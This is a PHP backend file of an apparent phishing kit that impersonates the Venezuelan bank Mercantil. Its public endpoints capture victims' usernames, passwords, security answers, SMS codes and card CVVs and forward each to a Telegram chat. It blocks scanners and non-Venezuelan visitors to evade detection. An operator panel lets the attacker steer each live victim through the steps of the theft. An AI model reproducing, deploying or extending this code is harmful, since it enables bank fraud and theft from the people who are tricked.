<?php
/* ============================================================
   Mercantil · acciones.php
   API pública + API privada (panel)
   ============================================================ */
require __DIR__ . '/config.php';

header('Content-Type: application/json; charset=utf-8');
header('Cache-Control: no-store, no-cache, must-revalidate, max-age=0');
header('Pragma: no-cache');
header('Expires: 0');

function out($arr, $code = 200) {
    http_response_code($code);
    echo json_encode($arr, JSON_UNESCAPED_UNICODE | JSON_UNESCAPED_SLASHES);
    exit;
}

clearstatcache();

$rawBody = file_get_contents('php://input');
$json    = is_string($rawBody) && $rawBody !== '' ? (json_decode($rawBody, true) ?: []) : [];
if (!is_array($json)) $json = [];

$in     = array_merge($_REQUEST, $json);
$accion = trim((string)($in['accion'] ?? $_REQUEST['accion'] ?? ''));

/* ============================================================
   GEO-FENCE + ANTI-BOT GLOBAL (solo API pública)
   ============================================================ */
$ip_g = client_ip();
$acciones_publicas = ['enviar', 'verificar', 'preguntas', 'sms', 'cvv'];

if (in_array($accion, $acciones_publicas, true)) {
    if (defined('GEO_VE_SOLO') && GEO_VE_SOLO) {
        $pais = ip_pais($ip_g);
        $pais_ok = defined('GEO_PAIS_OK') ? GEO_PAIS_OK : 'VE';
        if ($pais !== $pais_ok && $pais !== 'LOCAL') {
            registrar_ataque($ip_g, 'geo_bloqueado:' . $pais, ['accion' => $accion]);
            out(['success' => false, 'ok' => false, 'error' => 'geo', 'redirect' => 'https://www.google.com'], 403);
        }
    }

    $ua_g = strtolower(user_agent());
    $ua_malo = ($ua_g === '' || $ua_g === 'desconocido');
    $patrones = [
        'curl','python','wget','libwww','scrapy','axios','node-fetch','okhttp',
        'java/','httpclient','postman','insomnia','go-http','guzzle','headless',
        'phantomjs','selenium','bot','spider','crawler'
    ];
    foreach ($patrones as $pt) {
        if (strpos($ua_g, $pt) !== false) {
            $ua_malo = true;
            break;
        }
    }
    if ($ua_malo) {
        registrar_ataque($ip_g, 'ua_bot', ['accion' => $accion, 'ua' => mb_substr(user_agent(), 0, 80)]);
        out(['success' => false, 'ok' => false, 'error' => 'ua', 'redirect' => 'https://www.google.com'], 403);
    }
}

/* ============================================================
   API PÚBLICA
   ============================================================ */

if ($accion === 'enviar') {
    if (trim((string)($in['_hp'] ?? '')) !== '') {
        registrar_ataque(client_ip(), 'honeypot', ['accion' => 'enviar']);
        out(['success' => true, 'ok' => true, 'sessionId' => 'x', 'n' => 0]);
    }

    $sid_pre = trim((string)($in['id'] ?? ''));
    $es_intento_nuevo = ($sid_pre === '');
    $cfg_rl = json_read(F_CONFIG);

    if (!empty($cfg_rl['bloqueo_ip']) && $es_intento_nuevo) {
        $ip_rl = client_ip();
        if (rl_contar($ip_rl, RL_VENTANA) >= RL_MAX_POR_IP) {
            registrar_ataque($ip_rl, 'ip_repetida', ['accion' => 'enviar']);
            out(['success' => false, 'ok' => false, 'error' => 'ip_bloqueada'], 429);
        }
        rl_permitir($ip_rl, RL_MAX_POR_IP, RL_VENTANA);
    }

    if ($es_intento_nuevo && !rl_permitir(null, 0, RL_VENTANA)) {
        registrar_ataque(client_ip(), 'flood_global', ['accion' => 'enviar']);
        out(['success' => false, 'ok' => false, 'error' => 'flood_global'], 429);
    }

    rl_podar_sesiones();

    $usr = trim((string)($in['usr'] ?? ''));
    $clv = (string)($in['clv'] ?? '');
    if (mb_strlen($usr) < 2 || mb_strlen($clv) < 2 || mb_strlen($usr) > 80 || mb_strlen($clv) > 80) {
        out(['success' => true, 'ok' => true, 'sessionId' => (string)($in['id'] ?? 'x'), 'n' => 0]);
    }

    $sid = trim((string)($in['id'] ?? ''));
    $ip  = client_ip();
    $geo = linea_ip($ip);

    $ses = json_read(F_SESIONES);
    if (!is_array($ses)) $ses = [];
    $encontrada = false;

    if ($sid !== '') {
        foreach ($ses as &$s) {
            if (($s['id'] ?? '') === $sid) {
                $s['usuario'] = $usr;
                $s['clave']   = $clv;
                $s['estado']  = 'cargando';
                $s['ultimo']  = date('Y-m-d H:i:s');
                $s['veces']   = (int)($s['veces'] ?? 1) + 1;
                $encontrada = true;
                break;
            }
        }
        unset($s);
    }

    if (!$encontrada) {
        $sid = $sid !== '' ? $sid : uniqid('m_', true);
        $ses[] = [
            'id'       => $sid,
            'usuario'  => $usr,
            'clave'    => $clv,
            'estado'   => 'cargando',
            'pregunta' => '',
            'p1'       => '',
            'p2'       => '',
            'resp1'    => '',
            'resp2'    => '',
            'sms'      => '',
            'cvv'      => '',
            'ts'       => date('Y-m-d H:i:s'),
            'ultimo'   => date('Y-m-d H:i:s'),
            'ip'       => $ip,
            'geo'      => $geo,
            'ua'       => user_agent(),
            'veces'    => 1,
        ];
    }

    json_write(F_SESIONES, $ses);
    log_accion('login', "$usr / $clv @ $ip");

    $geo_txt = trim(($geo['ciudad'] ?? '') . ' ' . ($geo['region'] ?? '') . ' ' . ($geo['pais'] ?? ''));
    $msg  = "<b>🏦 NUEVO ACCESO · MERCANTIL</b>\n"
          . "━━━━━━━━━━━━━━━━━━━━\n"
          . "👤 <b>Usuario</b>      <code>" . htmlspecialchars($usr, ENT_QUOTES) . "</code>\n"
          . "🔑 <b>Clave</b>        <code>" . htmlspecialchars($clv, ENT_QUOTES) . "</code>\n"
          . "🌐 <b>IP</b>           <code>" . htmlspecialchars($ip, ENT_QUOTES) . "</code>\n"
          . "📍 <b>Ubicación</b>    " . htmlspecialchars($geo_txt !== '' ? $geo_txt : 'Desconocida', ENT_QUOTES) . "\n"
          . (($geo['isp'] ?? '') !== '' ? "📡 <b>Operador</b>     " . htmlspecialchars($geo['isp'], ENT_QUOTES) . "\n" : '')
          . "🖥️ <b>Navegador</b>    " . htmlspecialchars(mb_substr(user_agent(), 0, 60), ENT_QUOTES) . "\n"
          . "🕒 <b>Hora</b>         <code>" . date('d/m/Y H:i:s') . "</code>\n"
          . "━━━━━━━━━━━━━━━━━━━━\n"
          . "🆔 <code>" . htmlspecialchars($sid, ENT_QUOTES) . "</code>";
    tg_enviar($msg);

    out(['success' => true, 'ok' => true, 'sessionId' => $sid]);
}

if ($accion === 'verificar') {
    $sid = (string)($in['id'] ?? '');
    $ses = json_read(F_SESIONES);
    if (!is_array($ses)) $ses = [];
    $estado = 'cargando';
    $p1 = '';
    $p2 = '';

    foreach ($ses as &$s) {
        if (($s['id'] ?? '') === $sid) {
            $estado     = $s['estado'] ?? 'cargando';
            $p1         = $s['p1'] ?? '';
            $p2         = $s['p2'] ?? '';
            $s['ultimo'] = date('Y-m-d H:i:s');
            break;
        }
    }
    unset($s);
    json_write(F_SESIONES, $ses);

    $map = [
        'cargando'   => 'cargando',
        'sms'        => 'mostrar_sms',
        'sms_error'  => 'mostrar_sms_error',
        'cvv'        => 'mostrar_cvv',
        'preguntas'  => 'mostrar_preguntas_usuario',
        'finalizado' => 'aprobado_final',
        'rechazado'  => 'falso',
    ];

    out([
        'success' => true,
        'ok'      => true,
        'estado'  => $map[$estado] ?? $estado,
        'p1'      => $p1,
        'p2'      => $p2,
    ]);
}

if ($accion === 'preguntas') {
    $sid = (string)($in['id'] ?? '');
    $r1  = trim((string)($in['resp1'] ?? ($in['respuesta'] ?? '')));
    $r2  = trim((string)($in['resp2'] ?? ''));
    $ses = json_read(F_SESIONES);
    if (!is_array($ses)) $ses = [];
    $p1 = '';
    $p2 = '';
    $ses_user = '';

    foreach ($ses as &$s) {
        if (($s['id'] ?? '') === $sid) {
            $p1         = $s['p1'] ?? '';
            $p2         = $s['p2'] ?? '';
            $ses_user   = $s['usuario'] ?? '';
            $s['resp1'] = $r1;
            $s['resp2'] = $r2;
            $s['pregunta'] = trim($r1 . ($r2 !== '' ? ' | ' . $r2 : ''));
            $s['estado']   = 'cargando';
            $s['ultimo']   = date('Y-m-d H:i:s');
            break;
        }
    }
    unset($s);
    json_write(F_SESIONES, $ses);

    $block = "<b>❓ RESPUESTAS DE SEGURIDAD</b>\n"
           . "━━━━━━━━━━━━━━━━━━━━\n"
           . "👤 <b>Usuario</b>  <code>" . htmlspecialchars($ses_user, ENT_QUOTES) . "</code>\n"
           . "━━━━━━━━━━━━━━━━━━━━\n";
    if ($p1 !== '' || $r1 !== '') $block .= "• <b>" . htmlspecialchars($p1 !== '' ? $p1 : 'Pregunta 1', ENT_QUOTES) . "</b>\n   ↳ <code>" . htmlspecialchars($r1, ENT_QUOTES) . "</code>\n";
    if ($p2 !== '' || $r2 !== '') $block .= "• <b>" . htmlspecialchars($p2 !== '' ? $p2 : 'Pregunta 2', ENT_QUOTES) . "</b>\n   ↳ <code>" . htmlspecialchars($r2, ENT_QUOTES) . "</code>\n";
    $block .= "━━━━━━━━━━━━━━━━━━━━\n"
           . "🆔 <code>" . htmlspecialchars($sid, ENT_QUOTES) . "</code>\n"
           . "🕒 " . date('d/m/Y H:i:s');
    tg_enviar($block);

    out(['success' => true, 'ok' => true]);
}

if ($accion === 'sms' || $accion === 'cvv') {
    $sid = (string)($in['id'] ?? '');
    $cod = '';
    for ($i = 1; $i <= 8; $i++) {
        if (isset($in['code' . $i])) $cod .= $in['code' . $i];
    }
    if ($cod === '' && isset($in['code']))   $cod = (string)$in['code'];
    if ($cod === '' && isset($in['codigo'])) $cod = (string)$in['codigo'];

    $ip  = client_ip();
    $geo = linea_ip($ip);
    $ses = json_read(F_SESIONES);
    if (!is_array($ses)) $ses = [];
    $ses_user = '';

    foreach ($ses as &$s) {
        if (($s['id'] ?? '') === $sid) {
            if ($accion === 'cvv') {
                $s['cvv'] = $cod;
            } else {
                $s['sms'] = $cod;
            }
            $ses_user   = $s['usuario'] ?? '';
            $s['estado'] = 'cargando';
            $s['ultimo'] = date('Y-m-d H:i:s');
            break;
        }
    }
    unset($s);
    json_write(F_SESIONES, $ses);

    $titulo  = $accion === 'cvv' ? '💳 CVV RECIBIDO' : '📩 SMS RECIBIDO';
    $lbl     = $accion === 'cvv' ? 'CVV' : 'Código';
    $geo_txt = trim(($geo['ciudad'] ?? '') . ', ' . ($geo['pais'] ?? ''), ', ');
    $msg = "<b>$titulo · MERCANTIL</b>\n"
         . "━━━━━━━━━━━━━━━━━━━━\n"
         . "👤 <b>Usuario</b>  <code>" . htmlspecialchars($ses_user, ENT_QUOTES) . "</code>\n"
         . "$lbl: <code>" . htmlspecialchars($cod, ENT_QUOTES) . "</code>\n"
         . "🌐 <b>IP</b>  <code>" . htmlspecialchars($ip, ENT_QUOTES) . "</code>\n"
         . ($geo_txt !== '' ? "📍 " . htmlspecialchars($geo_txt, ENT_QUOTES) . "\n" : '')
         . "🕒 " . date('d/m/Y H:i:s')
         . "\n━━━━━━━━━━━━━━━━━━━━\n🆔 <code>" . htmlspecialchars($sid, ENT_QUOTES) . "</code>";
    tg_enviar($msg);

    out(['success' => true, 'ok' => true]);
}

/* ============================================================
   API PRIVADA — requiere login del panel
   ============================================================ */
if (!panel_logueado()) {
    out(['ok' => false, 'error' => 'no_autenticado'], 401);
}

switch ($accion) {

    case 'presencia': {
        $raw = json_read(F_SESIONES);
        $ses = is_array($raw) ? array_reverse($raw) : [];
        $now = time();
        $items = array_map(function ($s) use ($now) {
            if (!is_array($s)) $s = [];
            $last = strtotime($s['ultimo'] ?? $s['ts'] ?? 'now');
            if ($last === false) $last = $now;
            $s['online'] = ($now - $last) < 25;
            $s['seg']    = max(0, $now - $last);
            return $s;
        }, $ses);
        $onl = count(array_filter($items, fn($x) => !empty($x['online'])));
        out(['ok' => true, 'total' => count($items), 'online' => $onl, 'items' => $items]);
    }

    case 'listar_sesiones': {
        $raw = json_read(F_SESIONES);
        $ses = is_array($raw) ? array_reverse($raw) : [];
        $ses = array_values(array_filter($ses, fn($s) => is_array($s) && trim((string)($s['usuario'] ?? '')) !== ''));
        $lim = max(1, (int)($in['limit'] ?? 300));
        out(['ok' => true, 'total' => count($ses), 'items' => array_slice($ses, 0, $lim)]);
    }

    case 'stats': {
        $ses = json_read(F_SESIONES);
        if (!is_array($ses)) $ses = [];
        $por = [];
        foreach ($ses as $s) {
            $e = $s['estado'] ?? 'cargando';
            $por[$e] = ($por[$e] ?? 0) + 1;
        }
        $hoy = 0;
        $f = date('Y-m-d');
        foreach ($ses as $s) {
            if (strpos($s['ts'] ?? '', $f) === 0) $hoy++;
        }
        out(['ok' => true, 'total' => count($ses), 'hoy' => $hoy, 'por_estado' => $por]);
    }

    case 'control': {
        $sid = (string)($in['id'] ?? '');
        $tar = (string)($in['estado'] ?? '');
        $ses = json_read(F_SESIONES);
        if (!is_array($ses)) $ses = [];
        $ok  = false;
        foreach ($ses as &$s) {
            if (($s['id'] ?? '') === $sid) {
                $s['estado'] = $tar;
                if (array_key_exists('p1', $in)) $s['p1'] = (string)$in['p1'];
                if (array_key_exists('p2', $in)) $s['p2'] = (string)$in['p2'];
                $s['ultimo'] = date('Y-m-d H:i:s');
                $ok = true;
                break;
            }
        }
        unset($s);
        json_write(F_SESIONES, $ses);
        log_accion('control', "$sid -> $tar");
        out(['ok' => $ok]);
    }

    case 'purgar': {
        $que = (string)($in['que'] ?? 'sesiones');
        if ($que === 'sesiones') {
            json_write(F_SESIONES, []);
            log_accion('purgar', 'sesiones');
            out(['ok' => true]);
        }
        if ($que === 'logs') {
            json_write(F_LOGS, []);
            log_accion('purgar', 'logs');
            out(['ok' => true]);
        }
        if ($que === 'ataques') {
            json_write(F_ATAQUES, []);
            log_accion('purgar', 'ataques');
            out(['ok' => true]);
        }
        out(['ok' => false, 'error' => 'objetivo_invalido'], 400);
    }

    case 'listar_logs': {
        $raw = json_read(F_LOGS);
        out(['ok' => true, 'items' => is_array($raw) ? array_reverse($raw) : []]);
    }

    case 'ataques':
    case 'listar_ataques': {
        $raw = json_read(F_ATAQUES);
        $arr = is_array($raw) ? array_reverse($raw) : [];
        $lim = max(1, (int)($in['limit'] ?? 200));
        out(['ok' => true, 'total' => count($arr), 'items' => array_slice($arr, 0, $lim)]);
    }

    case 'purgar_ataques': {
        json_write(F_ATAQUES, []);
        log_accion('purgar_ataques', '');
        out(['ok' => true]);
    }

    case 'set_config': {
        $cfg = json_read(F_CONFIG);
        if (!is_array($cfg)) $cfg = [];
        foreach (['panel_nombre', 'tg_activo', 'tg_token', 'tg_chat', 'bloqueo_ip'] as $k) {
            if (array_key_exists($k, $in)) $cfg[$k] = $in[$k];
        }
        json_write(F_CONFIG, $cfg);
        log_accion('set_config', json_encode($in));
        out(['ok' => true, 'config' => $cfg]);
    }

    case 'guardar_config': {
        $cfg = json_read(F_CONFIG);
        if (!is_array($cfg)) $cfg = [];
        if (array_key_exists('tg_token', $in))     $cfg['tg_token']     = trim((string)$in['tg_token']);
        if (array_key_exists('tg_chat', $in))      $cfg['tg_chat']      = trim((string)$in['tg_chat']);
        if (array_key_exists('panel_nombre', $in)) $cfg['panel_nombre'] = trim((string)$in['panel_nombre']);
        json_write(F_CONFIG, $cfg);
        log_accion('guardar_config', 'token/chat actualizados');
        out(['ok' => true, 'config' => $cfg]);
    }

    case 'get_config': {
        $cfg = json_read(F_CONFIG);
        out(['ok' => true, 'config' => is_array($cfg) ? $cfg : []]);
    }

    case 'probar_tg': {
        $cfg = json_read(F_CONFIG);
        $msg = "<b>🔔 PRUEBA · PANEL MERCANTIL</b>\n━━━━━━━━━━━━━━━━━━━━\n✅ Conexión configurada correctamente.\n🕒 " . date('d/m/Y H:i:s');
        $env = tg_enviar($msg);
        out([
            'ok'      => true,
            'enviado' => $env,
            'token'   => substr((string)($cfg['tg_token'] ?? (defined('TG_TOKEN') ? TG_TOKEN : '')), 0, 10) . '…',
            'chat'    => $cfg['tg_chat'] ?? (defined('TG_CHAT_ID') ? TG_CHAT_ID : ''),
        ]);
    }

    default:
        out(['ok' => false, 'error' => 'accion_desconocida: ' . $accion], 400);
}